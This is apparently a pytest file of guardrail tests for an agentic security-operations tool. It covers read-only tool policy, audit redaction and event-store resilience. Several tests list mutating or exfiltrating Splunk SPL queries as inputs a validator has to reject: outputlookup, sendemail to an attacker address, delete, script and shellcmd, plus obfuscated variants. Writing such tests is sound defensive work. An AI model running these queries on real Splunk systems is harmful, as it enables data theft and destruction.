"""Tier 2 E2E boundary, security, guardrail, and negative tests for soclens-agentic-soc (F2-F10)."""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

import pytest

import tests.e2e.agentic_mocks as _mocks

# Re-export shared E2E fixtures for pytest discovery.
v21_workspace = _mocks.v21_workspace
agentic_workspace = _mocks.agentic_workspace
mock_rf_server = _mocks.mock_rf_server
mock_splunk_es_server = _mocks.mock_splunk_es_server
mock_s1_server = _mocks.mock_s1_server
mock_agentic_llm_server = _mocks.mock_agentic_llm_server
mock_osint_server = _mocks.mock_osint_server

pytestmark = [pytest.mark.e2e, pytest.mark.tier2]

def _find_tool(registry: Any, category: str, *keywords: str) -> Any:
    candidates = [t for t in registry.list_tools() if t.source_category == category]
    assert candidates, f"Expected registered tool in {category!r}"
    for kw in keywords:
        low = kw.lower()
        for tool in candidates:
            if low in tool.name.lower() or low in tool.description.lower():
                return tool
    return candidates[0]

# ==============================================================================
# F2: Read-Only Tool Surface & SPL Injection Guardrails (7 tests)
# ==============================================================================

@pytest.mark.feature("F2")
def test_tier2_f2_registry_rejects_non_readonly_and_forbidden_names() -> None:
    from soclens.agent_policy import SOURCE_CATEGORY_S1
    from soclens.agent_tools import ReadOnlyToolRegistry, ReadOnlyToolSpec

    registry = ReadOnlyToolRegistry()
    with pytest.raises((ValueError, TypeError)):
        registry.register(
            ReadOnlyToolSpec(
                name="safe_probe",
                source_category=SOURCE_CATEGORY_S1,
                description="bad spec",
                parameters_schema={"type": "object", "properties": {}},
                handler=lambda _args: {},
                readonly=False,  # type: ignore[arg-type]
            )
        )

    for forbidden in ("mitigate_threat", "update_alerts_v2", "update_notable", "create_case"):
        with pytest.raises((ValueError, KeyError)):
            registry.register(
                ReadOnlyToolSpec(
                    name=forbidden,
                    source_category=SOURCE_CATEGORY_S1,
                    description="forbidden mutation",
                    parameters_schema={"type": "object", "properties": {}},
                    handler=lambda _args: {},
                    readonly=True,
                )
            )

@pytest.mark.feature("F2")
def test_tier2_f2_validate_readonly_spl_blocks_all_mutating_commands() -> None:
    from soclens.agent_tools import validate_readonly_spl

    dangerous = [
        "index=main | outputlookup evil.csv",
        "index=main | outputcsv dump.csv",
        "index=main | collect index=summary",
        "index=main | tscollect namespace=foo",
        "index=main | sendemail to=attacker@evil.test",
        "index=main | sendalert email",
        "index=main | delete",
        "index=main | script python evil.py",
        "index=main | run shellcmd",
        "index=main | map search='search index=other'",
        "index=main | mcollect index=metrics",
        "index=main | meventcollect index=events",
    ]
    for spl in dangerous:
        ok, reason = validate_readonly_spl(spl)
        assert ok is False, f"Dangerous SPL was NOT blocked: {spl!r}"
        assert reason

@pytest.mark.feature("F2")
def test_tier2_f2_validate_readonly_spl_blocks_subsearch_bypass() -> None:
    from soclens.agent_tools import validate_readonly_spl

    ok, reason = validate_readonly_spl(
        "index=main [search index=notable | outputlookup sub_exfil.csv | return src]"
    )
    assert ok is False
    assert reason

@pytest.mark.feature("F2")
def test_tier2_f2_validate_readonly_spl_blocks_case_whitespace_multiline_tricks() -> None:
    from soclens.agent_tools import validate_readonly_spl

    tricks = [
        "index=main |   OuTpUtLoOkUp   evil.csv",
        "index=main\n|\noutputcsv\nevil.csv",
        "index=main | eval x=\"| safe\" |   COLLECT index=exfil",
    ]
    for spl in tricks:
        ok, reason = validate_readonly_spl(spl)
        assert ok is False, f"Obfuscated SPL trick bypassed validator: {spl!r}"
        assert reason

@pytest.mark.feature("F2")
def test_tier2_f2_validate_readonly_spl_handles_empty_or_whitespace() -> None:
    from soclens.agent_tools import validate_readonly_spl

    for empty_val in ("", "   ", "\n\t  "):
        ok, reason = validate_readonly_spl(empty_val)
        assert ok is False
        assert reason

@pytest.mark.feature("F2")
def test_tier2_f2_unknown_tool_execution_fails_closed_and_audits(agentic_workspace: Path) -> None:
    from soclens.agent_audit import AuditLogStore
    from soclens.agent_policy import AIPolicyConfig
    from soclens.agent_tools import build_default_readonly_registry

    registry = build_default_readonly_registry()
    audit = AuditLogStore()
    res = registry.execute(
        "mitigate_threat",
        {"threat_id": "thr-1"},
        mode="full_investigation",
        policy=AIPolicyConfig(),
        audit=audit,
        run_id="run-unk",
        event_key="s1_threat::thr-1",
        provider="ollama",
    )
    assert res.get("ok") is False or res.get("blocked") is True
    blocked = audit.query(run_id="run-unk", blocked_only=True)
    assert len(blocked) >= 1

@pytest.mark.feature("F2")
def test_tier2_f2_blocked_spl_executes_zero_splunk_http_requests(
    agentic_workspace: Path,
    mock_splunk_es_server: Any,
) -> None:
    from soclens.agent_audit import AuditLogStore
    from soclens.agent_policy import SOURCE_CATEGORY_SPLUNK, AIPolicyConfig
    from soclens.agent_tools import build_default_readonly_registry

    registry = build_default_readonly_registry()
    spl_tool = _find_tool(registry, SOURCE_CATEGORY_SPLUNK, "search", "spl")
    audit = AuditLogStore()

    res = registry.execute(
        spl_tool.name,
        {"spl": "index=main | outputlookup pwned.csv"},
        mode="full_investigation",
        policy=AIPolicyConfig(),
        audit=audit,
        run_id="run-spl-blk",
        event_key="rf_alert::a1",
        provider="ollama",
    )
    assert res.get("ok") is False or res.get("blocked") is True
    job_posts = [r for r in mock_splunk_es_server.requests_log if r["path"].endswith("/search/jobs")]
    assert job_posts == []
    assert len(audit.query(run_id="run-spl-blk", blocked_only=True)) >= 1

# ==============================================================================
# F3: Policy Engine Boundaries & Fail-Safe Recovery (6 tests)
# ==============================================================================

@pytest.mark.feature("F3")
def test_tier2_f3_evaluate_permission_denies_ask_only_even_when_all_toggles_on() -> None:
    from soclens.agent_policy import SOURCE_CATEGORY_RF, AIPolicyConfig, evaluate_tool_permission

    dec = evaluate_tool_permission(
        "rf_lookup_ioc_or_cve",
        SOURCE_CATEGORY_RF,
        True,
        "ask_only",
        AIPolicyConfig(cross_search_enabled=True, recorded_future_enabled=True),
    )
    assert dec.allowed is False
    assert dec.rule == "ask_only_no_tools"

@pytest.mark.feature("F3")
def test_tier2_f3_evaluate_permission_denies_when_cross_search_disabled() -> None:
    from soclens.agent_policy import SOURCE_CATEGORY_RF, AIPolicyConfig, evaluate_tool_permission

    dec = evaluate_tool_permission(
        "rf_lookup_ioc_or_cve",
        SOURCE_CATEGORY_RF,
        True,
        "full_investigation",
        AIPolicyConfig(cross_search_enabled=False),
    )
    assert dec.allowed is False
    assert dec.rule == "cross_search_disabled"

@pytest.mark.feature("F3")
@pytest.mark.parametrize(
    ("field_name", "category", "tool_name"),
    [
        ("splunk_search_enabled", "splunk_search", "splunk_search"),
        ("splunk_es_enabled", "splunk_es", "splunk_es_list_notables"),
        ("sentinelone_enabled", "sentinelone", "s1_list_threats"),
        ("recorded_future_enabled", "recorded_future", "rf_lookup_ioc_or_cve"),
        ("watchlists_osint_enabled", "watchlists_osint", "osint_enrich_target"),
    ],
)
def test_tier2_f3_evaluate_permission_denies_each_disabled_source(
    field_name: str,
    category: str,
    tool_name: str,
) -> None:
    from soclens.agent_policy import AIPolicyConfig, evaluate_tool_permission

    policy = AIPolicyConfig(**{field_name: False})
    dec = evaluate_tool_permission(tool_name, category, True, "full_investigation", policy)
    assert dec.allowed is False
    assert dec.rule == f"source_disabled:{category}"

@pytest.mark.feature("F3")
def test_tier2_f3_evaluate_permission_denies_tool_in_disabled_tools() -> None:
    from soclens.agent_policy import SOURCE_CATEGORY_S1, AIPolicyConfig, evaluate_tool_permission

    dec = evaluate_tool_permission(
        "s1_list_threats",
        SOURCE_CATEGORY_S1,
        True,
        "full_investigation",
        AIPolicyConfig(disabled_tools=["s1_list_threats"]),
    )
    assert dec.allowed is False
    assert dec.rule == "tool_disabled"

@pytest.mark.feature("F3")
def test_tier2_f3_evaluate_permission_denies_non_readonly_even_when_all_toggles_on() -> None:
    from soclens.agent_policy import SOURCE_CATEGORY_S1, AIPolicyConfig, evaluate_tool_permission

    dec = evaluate_tool_permission(
        "s1_list_threats",
        SOURCE_CATEGORY_S1,
        False,
        "full_investigation",
        AIPolicyConfig(),
    )
    assert dec.allowed is False
    assert dec.rule == "readonly_enforced"

@pytest.mark.feature("F3")
def test_tier2_f3_policy_store_recovers_safely_from_missing_and_corrupt_json(
    agentic_workspace: Path,
) -> None:
    from soclens.agent_policy import AIPolicyStore

    store = AIPolicyStore()
    missing_loaded = store.load()
    assert missing_loaded.background_triage_enabled is False
    assert missing_loaded.cross_search_enabled is True

    policy_file = agentic_workspace / ".soclens_cache" / "ai_policy.json"
    policy_file.parent.mkdir(parents=True, exist_ok=True)
    policy_file.write_text("{corrupt json!!!", encoding="utf-8")

    corrupt_loaded = store.load()
    assert corrupt_loaded.background_triage_enabled is False
    assert corrupt_loaded.max_tool_steps == 50

# ==============================================================================
# F4: Audit Redaction & Resilience Boundaries (5 tests)
# ==============================================================================

@pytest.mark.feature("F4")
def test_tier2_f4_redact_sensitive_data_nested_secret_formats() -> None:
    from soclens.agent_audit import redact_sensitive_data

    secrets = [
        "eyJhbGciOiJSUzI1NiJ9.eyJzdWIiOiIxMjM0In0.sigval123",
        "sk-live-secret-abcdef1234567890",
        "rf-token-secret-xyz987654321",
        "s1-apitoken-secret-000111222",
        "Passw0rd!SecretValue",
    ]
    payload = {
        "headers": {
            "Authorization": f"Bearer {secrets[0]}",
            "X-RFToken": secrets[2],
        },
        "nested": [
            {"ApiToken": secrets[3], "password": secrets[4]},
            {"raw": f"key={secrets[1]}"},
        ],
    }
    redacted = redact_sensitive_data(payload)
    dumped = json.dumps(redacted)
    for sec in secrets:
        assert sec not in dumped, f"Secret {sec!r} leaked after redaction!"

@pytest.mark.feature("F4")
def test_tier2_f4_audit_store_tolerates_missing_empty_and_corrupt_lines(
    agentic_workspace: Path,
) -> None:
    from soclens.agent_audit import AuditEntry, AuditLogStore

    store = AuditLogStore()
    assert store.query() == []

    audit_path = agentic_workspace / ".soclens_cache" / "ai_audit.jsonl"
    audit_path.parent.mkdir(parents=True, exist_ok=True)
    valid = AuditEntry(
        entry_id="ok-1",
        timestamp="2026-11-25T20:30:00Z",
        run_id="r-ok",
        event_key="rf_alert::a1",
        provider="ollama",
        mode="ask_only",
        event_type="decision",
    )
    store.append(valid)
    with audit_path.open("a", encoding="utf-8") as fh:
        fh.write("{broken partial json line\n")

    rows = AuditLogStore().query()
    assert [r.entry_id for r in rows] == ["ok-1"]

@pytest.mark.feature("F4")
def test_tier2_f4_audit_store_compound_filters_and_limit(agentic_workspace: Path) -> None:
    from soclens.agent_audit import AuditEntry, AuditLogStore

    store = AuditLogStore()
    for idx in range(6):
        store.append(
            AuditEntry(
                entry_id=f"c-{idx}",
                timestamp=f"2026-11-25T20:31:0{idx}Z",
                run_id="r-cmp",
                event_key="rf_alert::target" if idx % 2 == 0 else "rf_alert::other",
                provider="ollama",
                mode="full_investigation",
                event_type="blocked_action" if idx in (2, 4) else "tool_call",
                allowed=idx not in (2, 4),
            )
        )

    matched = store.query(event_key="rf_alert::target", blocked_only=True, limit=1)
    assert len(matched) == 1
    assert matched[0].allowed is False

@pytest.mark.feature("F4")
def test_tier2_f4_audit_store_persists_policy_change_and_error_entries(
    agentic_workspace: Path,
) -> None:
    from soclens.agent_audit import AuditEntry, AuditLogStore

    store1 = AuditLogStore()
    store1.append(
        AuditEntry(
            entry_id="pc-1",
            timestamp="2026-11-25T20:32:00Z",
            run_id="policy",
            event_key="",
            provider="",
            mode="",
            event_type="policy_change",
            payload={"splunk_search_enabled": False},
        )
    )
    store1.append(
        AuditEntry(
            entry_id="err-1",
            timestamp="2026-11-25T20:32:01Z",
            run_id="r-err",
            event_key="rf_alert::a1",
            provider="openai",
            mode="full_investigation",
            event_type="error",
            reason="HTTP 503",
        )
    )

    store2 = AuditLogStore()
    assert len(store2.query(event_type="policy_change")) == 1
    assert len(store2.query(event_type="error")) == 1

# ==============================================================================
# F5: Agent Orchestrator Loop Guardrails & Error Handling (6 tests)
# ==============================================================================

# ==============================================================================
# F6: Cross-Source Error & Boundary Handling (5 tests)
# ==============================================================================

@pytest.mark.feature("F6")
def test_tier2_f6_osint_disabled_fails_gracefully(agentic_workspace: Path) -> None:
    from soclens.agent_audit import AuditLogStore
    from soclens.agent_policy import SOURCE_CATEGORY_OSINT, AIPolicyConfig
    from soclens.agent_tools import build_default_readonly_registry
    from soclens.config import get_osint_config
    from tests.e2e.agentic_mocks import MockOSINTServer

    # 1. agentic_workspace preserves tests/conftest.py offline default
    assert get_osint_config().enabled is False

    # 2. Unconfigured OSINT client (lambda: None) fails gracefully with 0 network calls
    audit = AuditLogStore()
    reg_none = build_default_readonly_registry(osint_client=lambda: None)
    osint_tool_none = _find_tool(reg_none, SOURCE_CATEGORY_OSINT, "osint", "vuln", "enrich")
    res_none = reg_none.execute(
        osint_tool_none.name,
        {"target": "CVE-2024-3400", "kind": "vulnerability"},
        mode="full_investigation",
        policy=AIPolicyConfig(),
        audit=audit,
        run_id="run-osint-unconf",
    )
    assert res_none["ok"] is False
    assert not res_none.get("blocked")
    assert "not configured" in str(res_none.get("error") or "").lower()

    # 3. Policy watchlists_osint_enabled=False blocks before invoking MockOSINTServer
    with MockOSINTServer() as osint_srv:
        reg_srv = build_default_readonly_registry(
            osint_client=osint_srv.make_client(workspace_dir=agentic_workspace)
        )
        osint_tool = _find_tool(reg_srv, SOURCE_CATEGORY_OSINT, "osint", "vuln", "enrich")

        res_blocked = reg_srv.execute(
            osint_tool.name,
            {"target": "CVE-2024-3400", "kind": "vulnerability"},
            mode="full_investigation",
            policy=AIPolicyConfig(watchlists_osint_enabled=False),
            audit=audit,
            run_id="run-osint-policy-off",
        )
        assert res_blocked["ok"] is False
        assert res_blocked["blocked"] is True
        assert res_blocked["rule"] == "source_disabled:watchlists_osint"
        assert osint_srv.requests_log == []
        assert len(audit.query(run_id="run-osint-policy-off", blocked_only=True)) >= 1

        # 4. Offline 503 fault on localhost MockOSINTServer returns structured error outcome
        osint_srv.set_fault("/", 503, {"error": "OSINT offline unavailable"})
        res_503 = reg_srv.execute(
            osint_tool.name,
            {"target": "CVE-2024-3400", "kind": "vulnerability"},
            mode="full_investigation",
            policy=AIPolicyConfig(),
            audit=audit,
            run_id="run-osint-503",
        )
        assert res_503["ok"] is True
        vuln_outcome = res_503["result"]["osint_vuln"]
        assert vuln_outcome["status"] == "error"
        assert vuln_outcome["status_code"] == 503
        assert len(osint_srv.requests_log) >= 1

# ==============================================================================
# F7: Event Key Collision & Store Resilience Boundaries (5 tests)
# ==============================================================================

@pytest.mark.feature("F7")
def test_tier2_f7_mark_seen_batch_never_reemits_seen_events(agentic_workspace: Path) -> None:
    from soclens.event_tracker import EventAIStore, normalize_unique_event

    store = EventAIStore()
    batch = [
        normalize_unique_event("rf_alert", {"id": "dup-1", "title": "A"}),
        normalize_unique_event("rf_alert", {"id": "dup-1", "title": "A"}),
        normalize_unique_event("rf_alert", {"id": "dup-2", "title": "B"}),
    ]
    first = store.mark_seen_batch(batch)
    assert [e.native_id for e in first] == ["dup-1", "dup-2"]
    assert store.mark_seen_batch(batch) == []

@pytest.mark.feature("F7")
def test_tier2_f7_identical_native_ids_across_streams_and_tenants_never_collide() -> None:
    from soclens.event_tracker import make_event_key

    keys = {
        make_event_key("rf_alert", "same-100"),
        make_event_key("rf_playbook", "same-100"),
        make_event_key("s1_threat", "same-100"),
        make_event_key("s1_cloud_alert", "same-100"),
        make_event_key("splunk_es", "same-100", scope="tenant_a"),
        make_event_key("splunk_es", "same-100", scope="tenant_b"),
    }
    assert len(keys) == 6

@pytest.mark.feature("F7")
def test_tier2_f7_event_ai_store_handles_missing_empty_and_corrupt_json(
    agentic_workspace: Path,
) -> None:
    from soclens.event_tracker import EventAIStore

    store = EventAIStore()
    assert store.get_panels("rf_alert::nonexistent") == []
    assert store.has_investigation("rf_alert::nonexistent") is False

    panel_path = agentic_workspace / ".soclens_cache" / "event_ai_panels.json"
    panel_path.parent.mkdir(parents=True, exist_ok=True)
    panel_path.write_text("{corrupt!", encoding="utf-8")

    recovered = EventAIStore()
    assert recovered.get_panels("rf_alert::nonexistent") == []

@pytest.mark.feature("F7")
def test_tier2_f7_has_investigation_false_for_tracked_uninvestigated_event(
    agentic_workspace: Path,
) -> None:
    from soclens.event_tracker import EventAIStore, normalize_unique_event

    store = EventAIStore()
    ev = normalize_unique_event("s1_cloud_alert", {"id": "cld-only-seen", "title": "Cloud Alert"})
    assert store.upsert_event(ev) is True
    assert store.has_investigation(ev.event_key) is False

@pytest.mark.feature("F7")
def test_tier2_f7_multiple_investigations_preserve_ordered_history(
    agentic_workspace: Path,
) -> None:
    from soclens.agent_orchestrator import InvestigationResult
    from soclens.event_tracker import EventAIStore, normalize_unique_event

    ev = normalize_unique_event("rf_alert", {"id": "multi-1", "title": "Multi"})
    store = EventAIStore()
    for idx, mode in enumerate(("ask_only", "full_investigation"), start=1):
        store.attach_ai_response(
            ev,
            InvestigationResult(
                run_id=f"r-{idx}",
                event_key=ev.event_key,
                mode=mode,  # type: ignore[arg-type]
                provider="ollama",
                model="llama3.2:latest",
                question=f"Q{idx}",
                answer_markdown=f"Answer-{idx}",
                tool_calls=[],
                blocked_actions=[],
                status="completed",
                timestamp=f"2026-11-25T20:35:0{idx}Z",
            ),
        )

    reloaded = EventAIStore().get_panels(ev.event_key)
    assert [p.run_id for p in reloaded] == ["r-1", "r-2"]
    assert [p.mode for p in reloaded] == ["ask_only", "full_investigation"]

# ==============================================================================
# F8: Background Triage Guardrails & Shutdown (5 tests)
# ==============================================================================

